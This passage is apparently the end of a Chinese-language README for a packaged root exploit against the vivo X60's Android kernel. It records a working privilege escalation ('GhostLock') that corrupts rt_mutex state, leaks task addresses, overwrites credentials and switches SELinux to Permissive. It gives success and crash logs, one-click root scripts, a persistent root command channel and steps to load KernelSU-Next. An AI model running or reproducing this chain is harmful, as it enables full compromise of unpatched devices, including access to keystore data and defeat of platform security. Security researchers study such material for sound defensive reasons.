           before=[lkself]  after=[]        ← 验证通过
s2_cred    victim=0xffffff8943c97780 value=0xffffffc011b11970
s3_zero    victim=0xffffffc011b11974 value=0
R5_ROOTP=yes  R5_PROOF=yes
R5_HEALTH  ss=[1194]  up=252.84
```

**证据**：`ROOT_PROOF.txt`（`root root`）`id=uid=0(root)`，`rootp.txt`（`root root`）`uid=0 euid=0 gid=0`

### 12.2 第二次成功（打包脚本端到端）

**boot**：`f5507ca0-50d8-45ca-abfc-26731d51333e`

```
[+] 设备: 96503950640019S
[+] 推送完成
[+] md5 全部匹配
flipping SELinux (slot0)...      SELinux=Permissive OK
leakself n=1 pid=8639 cand=0xffffff8960c2e000
[verify] victim=0xffffff8960c2e790 before=[lkself] after=[]
candidate CONFIRMED as our task_struct
[cred] victim=0xffffff8960c2e780 value=0xffffffc011b11970
[zero] victim=0xffffffc011b11974 value=0
ROOT_OK
id=uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
ROOTD_START pid=8833
device: ss=1225 enforce=Permissive up=443.24
[+] ROOT 成功
```

### 12.3 root 通道验证

```
=== BEGIN 17:27:59 ===
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
---
Permissive
---
persistent.sqlite                 ← /data/misc/keystore（uid 2000 读不到）
vpnprofilestore.sqlite
---
CapEff:	0000003fffffffff
=== END rc=0 ===
```

### 12.4 崩溃案例归档（风险 1、2 的真实现场）

**案例 A：槽位复用（`+0x154`）**

```
[  1714.853992] twsh8_slot1: 9912
Unable to handle kernel paging request at ffffffc03d3fbc20
PC : rt_mutex_adjust_prio_chain+0x154
x21: ffffffc011c4d300      ← 槽 1（已被前面某次用脏）
x22: 0x10
x0 : ffffffc03d3fbbe8
```

**案例 B：`+0x114` 死循环（软锁死）**

```
[  728.012722] watchdog: BUG: soft lockup - CPU#0 stuck for 23s! [twsh8_slot2:9978]
pc : _raw_spin_unlock_irq+0x1c/0x50
lr : rt_mutex_adjust_prio_chain+0x114/0x894
x21: ffffffc03f883c80      ← orig_lock，在已释放的内核栈上
x25: ffffffc03f883be8      ← 悬空 waiter（栈 + 0x3BE8）
x26: ffffff88e20b0854      ← &task->pi_lock（task + 0x854 ✓）
→ 无 panic 记录，硬件看门狗复位
```

**案例 C：`+0x7ec` rb 不变量 BUG**

```
[  939.565726] twsh8_slot3: 14014
PC : rt_mutex_adjust_prio_chain+0x7ec     → brk #0x800
x21: ffffffc011c4d200
x22: 0x0000000000000010
```

三个案例的共同点：**都是内核拒绝/崩溃后自动重启，设备完好，无分区损伤。**

---

## 十三、速查卡

### 一键 root

```powershell
adb reboot
# 等 100 秒
powershell -ExecutionPolicy Bypass -File Windows\root.ps1
```

### 执行 root 命令

```powershell
powershell -ExecutionPolicy Bypass -File Windows\rootshell.ps1 -Cmd "id"
```

### 手动通道

```sh
adb shell "echo 'id' > /data/local/tmp/rootcmd.txt"
adb shell cat /data/local/tmp/rootout.txt
```

### 健康检查

```sh
adb shell "/data/local/tmp/ztest; pidof system_server; cat /proc/sys/kernel/random/boot_id"
```

### 卡死了

```sh
adb reboot          # 先软重启
# 无效 → 长按电源键 10 秒
```

### 铁律

```
1. 必须重启后的第一个 boot
2. 同一 boot 只跑一次
3. 观测到效果立刻杀进程，绝不等到 sched actor done
4. comm 探针必须通过才继续
5. 目标进程绝不调用 setuid
6. 绝不往 /system /vendor /boot 写东西
7. 绝不要 rmmod
8. 拿到 root 后尽快做完，然后重启
```
---

## 十四、KSU 适配完整记录（已跑通）

> 目标：在 **BL 锁定、没有匹配的内核源码、不能刷 boot** 的 X60 上跑起 KernelSU-Next（LKM 模式）。
> 结果：已跑通。管理器显示「工作中 / LKM (GK1) / v3.4.2 (33355-5) Custom」，`su` 返回 `uid=0 context=u:r:ksu:s0`。

---

### 1. 设备与内核基线

| 项 | 值 |
| --- | --- |
| 机型 | vivo X60 / V2046A / PD2046（Exynos 1080，S5E9815） |
| 系统 | Android 13（SDK 33），build `PD2046_A_7.7.24` |
| 内核 | `5.4.210-android11-2-ga33ed033e3ff`，2025-09-29 编译 |
| 编译器 | clang 12.0.5（r416183b，build 7284624）+ LLD 12.0.5 |
| KASLR | 关闭（`nokaslr`），内核基址固定 `_text = 0xffffffc010080000` |
| bootloader | 锁定，**禁止改 boot / 刷镜像**（改 boot 即变砖） |

因此只能走 **内存型 LKM**：先用 GhostLock 拿到临时 uid0，再 `insmod kernelsu.ko`。重启即失效，但不动任何分区。

---

### 2. 关键难点与解法

#### 2.1 没有可用的内核源码

官方开源平台只有 X60 Pro（同芯片、内核不同），`X60_Pro_kernel_oss.tar.gz` 实际是 Linux **4.19.152**，与 5.4.210 不符，不能用。

解法：**从设备自己的 vmlinux 里抠 kheaders**。

- 设备 `/proc/config.gz` 存在（`CONFIG_IKCONFIG=y`）→ 拿到精确 config；
- `/proc/kheaders.tar.xz` 在 root 下也不存在（虽然 `CONFIG_IKHEADERS=y`），但 vmlinux 里内嵌了 kheaders blob；
- 用 `extract_kheaders.py` 在 vmlinux 中搜 `\xfd7zXZ\x00`，按 VA→file offset 换算取出 blob，解压得到完整内核头；
- 解压出的 `utsrelease.h` 正是 `5.4.210-android11-2-ga33ed033e3ff` —— **这是设备真实编译用的头文件，比反编译或推测都准**。

#### 2.2 编译树

用 `android_kernel_sony_sm8350`（5.4.229）当骨架，把 `SUBLEVEL` 改成 `210`，把上一步的头文件与 config 覆盖进去。

必须带完整交叉参数，否则会按 x86 编：

```
make O=out ARCH=arm64 LLVM=1 LLVM_IAS=1 CROSS_COMPILE=aarch64-linux-gnu- CC=clang LD=ld.lld
```

`security/selinux/flask.h` 要现场生成：先注释 `classmap.h` 里的 `#if CAP_LAST_CAP > CAP_AUDIT_READ #error`，再用 `scripts/selinux/genheaders` 生成。

config 里还有个坑，vivo 构建机路径：

```
CONFIG_UNUSED_KSYMS_WHITELIST="/opt/workspace/gphone/Exynos9815/PD2046/dynamic_build_.../abi_symbollist.raw"
```

该路径本机不存在，置空即可。

#### 2.3 vermagic 与 CRC 对齐

- 目标 vermagic：`5.4.210-android11-2-ga33ed033e3ff SMP preempt mod_unload modversions aarch64`
- `module_layout` CRC 必须等于设备 `Module.symvers` 里的 `0x2ff52885`

先用最小的 `hello.ko` 做门禁：

```
insmod_rc=0
dmesg: X60HELLO: loaded, sizeof(task_struct)=4096 cred_off=1920 comm_off=1936 sizeof(cred)=176
```

偏移与实测一致、vermagic 逐字相同、CRC 相同，环境才算对上。

#### 2.4 符号解析（核心一步）

KSU 模块引用的一部分内核符号没有 `EXPORT_SYMBOL`，编译后留下 `SHN_UNDEF`，insmod 会报 `Unknown symbol`。

解法（参考 `KearChen/xper5-so53b-docomo-root` 的 `resolve_symbols.py`）：

1. root 下读设备 `/proc/kallsyms`（地址非 0），得到「符号名 → 绝对地址」；
2. 解析 `.ko` 的 ELF：导出符号保持 `SHN_UNDEF`，交给内核重定位；**非导出符号改成 `SHN_ABS` 并直接填绝对地址**；
3. KASLR 关闭，地址静态，delta = 0，不需要每次 boot 重算。

本次结果：导出符号保留 **136** 个、非导出绝对化 **64** 个、缺口 **0**。

#### 2.5 编译参数

```
-fno-pic -mcmodel=large -fno-sanitize-trap=cfi -fsanitize-recover=cfi
```

KSU 源码侧另有 6~10 处补丁（`patch_ksu.py`，主要适配 5.4 的 hook 与路径处理）。

#### 2.6 uapi 版本要和管理器对上

- 先编 **uapi 6 / 34678**（KSU v4.1.0）→ 能 insmod，但管理器红字「管理器版本 5 过低，需升级至 6」；
- 公开 release 只有 uapi 5 的 **v3.4.2 (33355)**，于是重编 **uapi 5 / 33355** → 红字消失。

最终用的是 `kernelsu_x60_uapi5.ko`（540,792 字节，md5 `d70e9111e03dc7560824985c856d3229`）。

---

### 3. 运行时链路

```
GhostLock 临时 root（uid0）
        ↓
insmod kernelsu.ko（LKM 接管，建立 ksu 域）
        ↓
ksud 安装到 /data/adb/ksud
        ↓
ksud debug set-manager com.rifsxd.ksunext    # 注册管理器
ksud debug sulogd                            # 起日志守护
        ↓
管理器「工作中 / LKM (GK1)」，su 可用
```

细节：

- `/data/adb` 是 `700 root`，shell 无法遍历，ksud 相关操作必须走 `su -c`；
- `ksud debug set-manager` 会附带打印 `Can't find service: activity`（root 进程没有 binder 环境），不影响写入；
- `ksud` 没有 `su` 子命令，`ksud debug su` 也不支持 `-c`；
- **`rmmod kernelsu` 会立刻 panic**，换版本只能整机重启；
- 重启后 LKM 消失，需要重新跑一遍（这就是"临时 root"）。

---

### 4. 包内文件说明

```
X60_KSU_适配包/
├─ README.md                     ← 本文件
├─ bin/
│  ├─ kernelsu.ko                ← 适配后的 KSU-Next LKM（uapi5 / 33355，md5 d70e9111…）
│  ├─ ksud                       ← 对应版本用户态守护（7,059,584 B）
│  ├─ twsh8 / twsh8_slot1~3      ← GhostLock 写原语（4 个槽位）
│  ├─ leakself                   ← perf sample 泄漏 task 地址
│  ├─ p                          ← 常驻 root 命令通道
│  └─ ztest                      ← 零页探测
├─ scripts/
│  ├─ doroot.sh                  ← W1 切 Permissive + W2 换 init_cred 拿 uid0
│  ├─ ksu_on.sh                  ← 主流程：提权 → insmod → 注册管理器 → 验证 → 自动跳转
│  └─ open_manager.sh            ← 单独用的「自动跳转管理器」脚本
├─ apk/
│  └─ KernelSU_Next_v3.4.2_33355.apk
├─ tools/
│  └─ ksu_on.bat                 ← Windows 一键（push + 执行 + 唤醒 + 跳转）
└─ meta/
   ├─ Module.symvers             ← 设备符号表（CRC 对齐用）
   ├─ kallsyms.txt               ← 设备 kallsyms 快照（符号绝对地址）
   └─ x60_kernel_config          ← 设备 /proc/config.gz 解出的 config
```

#### 用法（设备已经是临时 root）

```sh
adb push bin/* /data/local/tmp/
adb push scripts/* /data/local/tmp/
adb shell su -c "sh /data/local/tmp/ksu_on.sh"
```

`ksu_on.sh` 结束会自己唤醒屏幕并 `am start` 管理器；也可单独执行 `open_manager.sh`。

---

### 5. 验证结果

- `grep kernelsu /proc/modules` → `kernelsu 462848 ... Live 0x0 (O)`
- `su -c id` → `uid=0(root) gid=0(root) context=u:r:ksu:s0`
- `ksud debug version` → `Kernel Version: 33355`
- 管理器首页：工作中 / LKM (GK1) / 越狱模式 / v3.4.2 (33355-5) Custom / Hook 模式 Kprobes / 超级用户 1

冷启动实测（重启 → Shizuku 拉起 → 部署 → 一键脚本）：W1 切 Permissive 约 1 秒，随后 leakself → W2 → insmod 全部成功，设备不崩，脚本自动跳转管理器。

---

### 6. 已知限制

1. 必须先有 GhostLock 的 uid0 才能 insmod，不是持久化 root；
2. 每次重启都要重跑，且 doroot 要在该 boot 第一次执行（假锁槽每 boot 只有 14 个）；
3. `rmmod` 会 panic，不要卸载换版本；
4. 管理器与模块的 **uapi 版本必须一致**（本机为 5），否则管理器报版本过低；
5. `kernelsu.ko` 与 `ksud` 必须成对使用，不要混用其他版本。
